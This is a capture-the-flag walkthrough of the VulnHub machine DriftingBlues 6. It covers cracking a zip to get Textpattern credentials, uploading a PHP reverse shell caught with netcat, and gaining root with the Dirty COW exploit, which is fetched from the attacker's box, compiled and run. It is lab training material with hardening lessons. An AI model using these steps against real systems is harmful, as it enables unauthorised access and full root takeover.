
# DriftingBlues 6 — VulnHub

| Field | Value |
|-------|-------|
| Platform | VulnHub |
| Difficulty | Easy |
| OS | Linux (Debian) |
| Target IP | 192.168.56.170 |
| Date | 2026-12-22 |

## Summary

DriftingBlues 6 is a Debian box with a single open port, 80, serving Apache 2.2.22 and a Textpattern CMS. The web root pointed the way itself: `robots.txt` named the CMS admin path and dropped a hint to add `.zip` to the directory brute force. That turned up a password protected `spammer.zip`, which I cracked with `zip2john` and John to recover the credentials for Textpattern. Logged in, I used the CMS file manager to upload a PHP reverse shell and caught a session as **www-data**. The kernel was an old 3.2, so privilege escalation was the Dirty COW exploit (`CVE-2016-5195`, the `/etc/passwd` variant), which added a root level `firefart` account and gave me the flag.

This was a graybox exercise: I already knew the network the target sat on, so recon started from host discovery rather than OSINT.

## Setup

I downloaded the machine and imported it into the virtualizer. Same note as the previous box: the disk bus has to be set correctly or the VM will not boot far enough to reach a prompt. The stated objective is simply to get root.

For networking I reused the isolated `ctf-lab` virtual network and put both Kali and the target on it. This time the `rtl8139` model did not bring the interface up, so I switched the target to the `e1000e` NIC model, which the Debian kernel was happy with, and the box came up on the network.

![The target's virtual NIC set to e1000e on the isolated ctf-lab network](<images/Pasted image 20261222111820.png>)

## 1. Reconnaissance

I knew the network but not the target's address, so I started with a host discovery sweep.

```bash
nmap -sn 192.168.56.0/24
```

The `-sn` flag is a ping sweep with no port scan. Three hosts answered: the gateway (`.1`), my Kali box (`.10`), and the target at **192.168.56.170**.

![Ping sweep showing three live hosts, the target at .170](<images/Pasted image 20261222113728.png>)

A quick ping confirmed it was alive and responding.

```bash
ping -c 3 192.168.56.170
```

![The target replies to ping](<images/Pasted image 20261222113941.png>)

With the address confirmed, I ran a fast TCP scan of the common ports and saved the output.

```bash
nmap -F 192.168.56.170 -oN tcp-scan.txt
```

Only one port came back: **80/tcp (http)**. A very narrow surface.

![Fast TCP scan: only port 80 open](<images/Pasted image 20261222120136.png>)

UDP is easy to ignore and sometimes the way in, so I scanned it too. Everything came back in ignored states, nothing useful.

```bash
nmap -F -sU 192.168.56.170 -oN upd-scan.txt
```

![UDP scan: all ports in ignored states](<images/Pasted image 20261222120438.png>)

Because the TCP surface was so small, I did not want to miss a service on a high port, so I ran a full scan across all 65,535 ports.

```bash
sudo nmap -sS -p- -n -Pn -T4 192.168.56.170 -oN fullportscan.txt
```

It confirmed the picture: port **80** really is the only thing open. Whatever the way in was, it lived in the web application.

![Full TCP scan across all ports, still only 80 open](<images/Pasted image 20261222124545.png>)

## 2. Enumeration

With the surface down to one port, I pointed version and OS detection at it.

```bash
nmap -p 80 -A -T3 192.168.56.170 -oN escan1.txt
```

This gave me the first real details: **Apache httpd 2.2.22 ((Debian))**, a page titled `driftingblues`, an OS fingerprint of **Linux 3.2 to 3.16**, and, importantly, `robots.txt` with one disallowed entry pointing at **`/textpattern/textpattern`**. That last line named both a CMS and its admin path.

![Full service and OS detection: Apache 2.2.22, robots.txt pointing at /textpattern/textpattern](<images/Pasted image 20261222125714.png>)

As an alternative I also confirmed the open port from Metasploit's TCP port scanner, which agreed: 80 open.

![The Metasploit auxiliary port scanner confirms 80 open](<images/Pasted image 20261222131137.png>)

Then I opened the site in a browser. The page is a plain "Drifting Blues Tech" notice, "please don't hack / enough is enough!!!", over an album cover image.

![The DriftingBlues web page: please don't hack, enough is enough](<images/Pasted image 20261222131922.png>)

I read the page source, which is always worth doing. There was an HTML comment telling me to "please hack vvmlist.github.io instead." That is a distraction aimed off the box, so I noted it and moved on.

![An HTML comment in the page source pointing at an external site](<images/Pasted image 20261222132149.png>)

The browser network tab showed the only extra resource the page pulled was `db.png`, the album image. Nothing hidden in there.

![The network tab shows the page only loads db.png](<images/Pasted image 20261222132452.png>)

Next I ran nikto for a broader look at the web server.

```bash
nikto -h http://192.168.56.170 -o niktoscan.txt
```

It flagged the server as **Apache 2.2.22 (Debian)**, an ETag inode leak (`CVE-2003-1418`), the allowed methods **OPTIONS, GET, HEAD, POST**, and the default `/icons/README` file. Useful context, but nothing directly exploitable.

![nikto results, part one: Apache 2.2.22, ETag inode leak](<images/Pasted image 20261222133924.png>)

![nikto results, part two: allowed methods and /icons/README](<images/Pasted image 20261222134036.png>)

The real work was directory brute forcing. I ran gobuster with a common wordlist and a few extensions.

```bash
gobuster dir -u http://192.168.56.170 -w /usr/share/wordlists/dirb/common.txt -x php,txt,html
```

![gobuster starting against the web root](<images/Pasted image 20261222140537.png>)

It found `db`, `index.html`, `robots.txt`, a `server-status` (403), and a **301 redirect to `/textpattern/`**, which lined up with the robots hint.

![gobuster results: textpattern, robots, db and more](<images/Pasted image 20261222140604.png>)

So I read `robots.txt` directly. It disallowed `/textpattern/textpattern`, and below that left a very on the nose hint: **"dont forget to add .zip extension to your dir-brute ;)"**.

![robots.txt disallowing the CMS path and hinting at a .zip dir-brute](<images/Pasted image 20261222141203.png>)

Browsing to `/textpattern/textpattern/` confirmed the lead: a **Textpattern** CMS login panel, with "driftingblues" in the footer.

![The Textpattern admin login panel](<images/Pasted image 20261222141637.png>)

Textpattern is a free, open source PHP CMS, so it was worth looking up what public exploits existed for it.

![Textpattern described as an open source PHP CMS](<images/Pasted image 20261222151823.png>)

## 3. Cracking the password protected zip

Before chasing a login I checked what the exploits actually required. The notable Textpattern exploits, the **4.8.8** and **4.8.3** arbitrary file upload / RCE entries, are both **authenticated**. That meant I needed valid credentials first, which turned my attention back to the `.zip` hint in `robots.txt`.

![Exploit-DB: Textpattern 4.8.8 authenticated file upload / RCE](<images/Pasted image 20261222152343.png>)

![Exploit-DB: Textpattern 4.8.3 authenticated RCE (CVE-2021-47888)](<images/Pasted image 20261222152646.png>)

I re-ran gobuster, this time adding the `zip` extension as the hint suggested. A short wordlist only returned the `.hta*` noise, so I switched to a larger list.

```bash
gobuster dir -u http://192.168.56.170/ -w /usr/share/wordlists/dirb/common.txt -x zip
```

![gobuster with the zip extension, first pass](<images/Pasted image 20261222164243.png>)

```bash
gobuster dir -u http://192.168.56.170/ -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -x zip
```

The bigger list paid off: a **`spammer`** entry and a **`spammer.zip`**, both returning 200.

![gobuster with the medium wordlist finds spammer and spammer.zip](<images/Pasted image 20261222164810.png>)

I pulled both down with wget.

```bash
wget http://192.168.56.170/spammer
wget http://192.168.56.170/spammer.zip
```

![Downloading spammer](<images/Pasted image 20261222164954.png>)

![Downloading spammer.zip](<images/Pasted image 20261222165109.png>)

Trying to unzip it immediately asked for a password, so the archive was encrypted.

```bash
unzip spammer.zip
```

![unzip prompts for a password on creds.txt](<images/Pasted image 20261222165337.png>)

That is exactly what `zip2john` is for. I extracted the hash from the archive into a file.

```bash
zip2john spammer.zip > hashzip.txt
cat hashzip.txt
```

![zip2john producing the PKZIP hash](<images/Pasted image 20261222170403.png>)

Then John the Ripper against it. It cracked the zip password quickly: **`myspace4`**.

```bash
john hashzip.txt
```

![John cracks the zip password: myspace4](<images/Pasted image 20261222170522.png>)

With the password I could open the archive. Inside was `creds.txt`, holding a username and password pair: **`mayer:lionheart`**.

```bash
unzip spammer.zip
cat creds.txt
```

![The archive extracts creds.txt, which contains mayer:lionheart](<images/Pasted image 20261222171348.png>)

## 4. Foothold

I took `mayer:lionheart` back to the Textpattern login panel.

![Logging into Textpattern as mayer](<images/Pasted image 20261222192313.png>)

The credentials worked and dropped me into the CMS admin area.

![The Textpattern admin dashboard after logging in](<images/Pasted image 20261222192428.png>)

The footer gave the exact version, **Textpattern CMS 4.8.3**, which matches the authenticated RCE I had found earlier. Rather than run the exploit script, I used the simplest route the CMS already offered: an authenticated user can upload files, so I would upload a PHP reverse shell and trigger it.

![The footer confirms Textpattern CMS v4.8.3](<images/Pasted image 20261222192501.png>)

I grabbed pentestmonkey's `php-reverse-shell.php`, the standard one.

![pentestmonkey's php-reverse-shell on GitHub](<images/Pasted image 20261222201436.png>)

```bash
wget https://raw.githubusercontent.com/pentestmonkey/php-reverse-shell/master/php-reverse-shell.php
```

![Downloading php-reverse-shell.php](<images/Pasted image 20261222201709.png>)

I opened it and edited the two lines the script flags with `// CHANGE THIS`: the callback IP and port.

![Editing the IP and port in php-reverse-shell.php](<images/Pasted image 20261222202303.png>)

I started a netcat listener.

```bash
nc -nvlp 9300
```

![A netcat listener waiting on 9300](<images/Pasted image 20261222201924.png>)

Then I uploaded the shell through the CMS file manager. It landed as a Live file.

![php-reverse-shell.php uploaded in the Textpattern file manager](<images/Pasted image 20261222202605.png>)

![The uploaded file's edit page in Textpattern](<images/Pasted image 20261222203116.png>)

My first attempt caught nothing, which was my own doing on two counts: I had left the callback IP pointing at the target instead of my Kali box, and uploading the file is not the same as running it. A PHP file only executes when the web server is actually asked for it, so I needed to find where the upload lived. I ran gobuster against the CMS directory.

```bash
gobuster dir -u http://192.168.56.170/textpattern/ -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -x php
```

It listed `images/`, **`files/`** and `themes/`. The file manager stores uploads under `files/`.

![gobuster on /textpattern/ reveals the files/ directory](<images/Pasted image 20261222204123.png>)

Browsing to `/textpattern/files/` showed my shell sitting there.

![Index of /textpattern/files/ listing php-reverse-shell.php](<images/Pasted image 20261222204346.png>)

I fixed the callback details (my Kali IP, and this time a listener on 9292), re-requested the file from the browser, and the shell called back. The connection landed as **uid=33(www-data)** on `driftingblues`, kernel **3.2.0-4-amd64 Debian**.

```bash
nc -nvlp 9292
```

![The reverse shell connects back as www-data on a 3.2 Debian kernel](<images/Pasted image 20261222205303.png>)

## 5. Privilege escalation

The shell was a bare `/bin/sh`. I first tried to upgrade to a better shell by binding one with netcat's `-e`, but www-data could not bind, so I dropped that and started enumerating for a privilege path. Reading `/etc/passwd` showed only `root` had a real login shell, so there was no other user to pivot through.

```bash
whoami
cat /etc/passwd
```

![www-data reads /etc/passwd, only root has a login shell](<images/Pasted image 20261222230033.png>)

`sudo` was not even installed, which ruled out the usual sudo misconfiguration path. The useful detail was the kernel: `uname -a` reported **3.2.0-4-amd64 (Debian 3.2.78-1)**, which is old enough to be a kernel exploit candidate.

```bash
sudo -l
uname -a
```

![sudo is not found; uname shows a 3.2 kernel](<images/Pasted image 20261222231515.png>)

A 3.2 kernel points straight at **Dirty COW** (`CVE-2016-5195`). I used the `/etc/passwd` variant (EDB-ID 40839), which writes a new root level user called `firefart` directly into `/etc/passwd`.

![Exploit-DB: Dirty COW, the /etc/passwd method (EDB 40839, CVE-2016-5195)](<images/Pasted image 20261222232442.png>)

I downloaded the exploit on Kali and renamed it.

```bash
wget https://www.exploit-db.com/download/40839
mv 40839 exploit.c
```

![Downloading the Dirty COW exploit and renaming it to exploit.c](<images/Pasted image 20261223010316.png>)

To get it onto the target I served it from Kali with a quick HTTP server (`python3 -m http.server 80`) and pulled it down from the shell. A look at `/` showed `/tmp` was world writable, so that was the place to work from.

![Listing / from the www-data shell, /tmp is world writable](<images/Pasted image 20261223010730.png>)

On the target I fetched the source, compiled it, and ran it. The exploit asks for a new password for the `firefart` account, and I gave it `1234`.

```bash
wget http://192.168.56.10/exploit.c
gcc -pthread exploit.c -o exploit -lcrypt
./exploit
```

![On the target: wget, gcc compile, and running the exploit](<images/Pasted image 20261223015954.png>)

Reading `/etc/passwd` confirmed it worked: a new first line, `firefart:...:0:0:pwned:/root:/bin/bash`, a **uid 0** account sharing root's home.

![/etc/passwd now starts with the firefart root account](<images/Pasted image 20261223021616.png>)

Switching to it with `su` failed at first with "must be run from a terminal", the usual problem with a raw reverse shell that has no proper tty.

![su firefart fails: must be run from a terminal](<images/Pasted image 20261223033041.png>)

I spawned a pseudo terminal with Python, then `su firefart` with the password I had set. `id` came back **uid=0(firefart) gid=0(root)**.

```bash
python -c 'import pty; pty.spawn("/bin/sh")'
su firefart
```

![A pty is spawned, su firefart succeeds, id shows uid=0](<images/Pasted image 20261223033513.png>)

From there it was root. I went to `/root` and read the flag, which is an ASCII troll face and a "congratulations!" line. Box done.

```bash
cd /root
cat flag.txt
```

![The root flag: an ASCII troll face and congratulations](<images/Pasted image 20261223033733.png>)

## 6. Lessons

- **The box told me the path.** `robots.txt` named the CMS admin directory and handed over the `.zip` hint. Reading it carefully, rather than only feeding it to a scanner, is what led to `spammer.zip` and the credentials.
- **Enumeration beat a narrow surface.** With only port 80 open there was no shortcut. The win came from layering recon: full port scan to be sure, then web enumeration with gobuster, and extending the brute force with the hinted extension instead of stopping at the defaults.
- **Password protected does not mean safe.** A weak zip password fell in seconds to `zip2john` and John. The archive handed over reusable credentials, which is exactly why cracked loot matters in a report.
- **A web shell needs to be reached, not just uploaded.** My first callback failed partly because I had not requested the uploaded file. Finding the `files/` directory and requesting the script is what actually executed it, and I also had to point the callback at my own box, not the target.
- **Old kernel, simple privesc.** `www-data` had no sudo and no other users to pivot through, so the 3.2 kernel was the path. Dirty COW's `/etc/passwd` variant created a clean root account, and a pty was needed before `su` would work.
- **What hardening would have caught this:** the `robots.txt` hints, the exposed `spammer.zip`, and an out of date Textpattern were the whole chain, so not advertising sensitive paths, not leaving credential archives in the web root, and patching the CMS would each have broken it. The old kernel should have been patched out of Dirty COW range years ago. On the monitoring side, the file upload, the reverse shell callback and the new uid 0 account are the kind of activity the detection work in `docs/` is meant to catch.
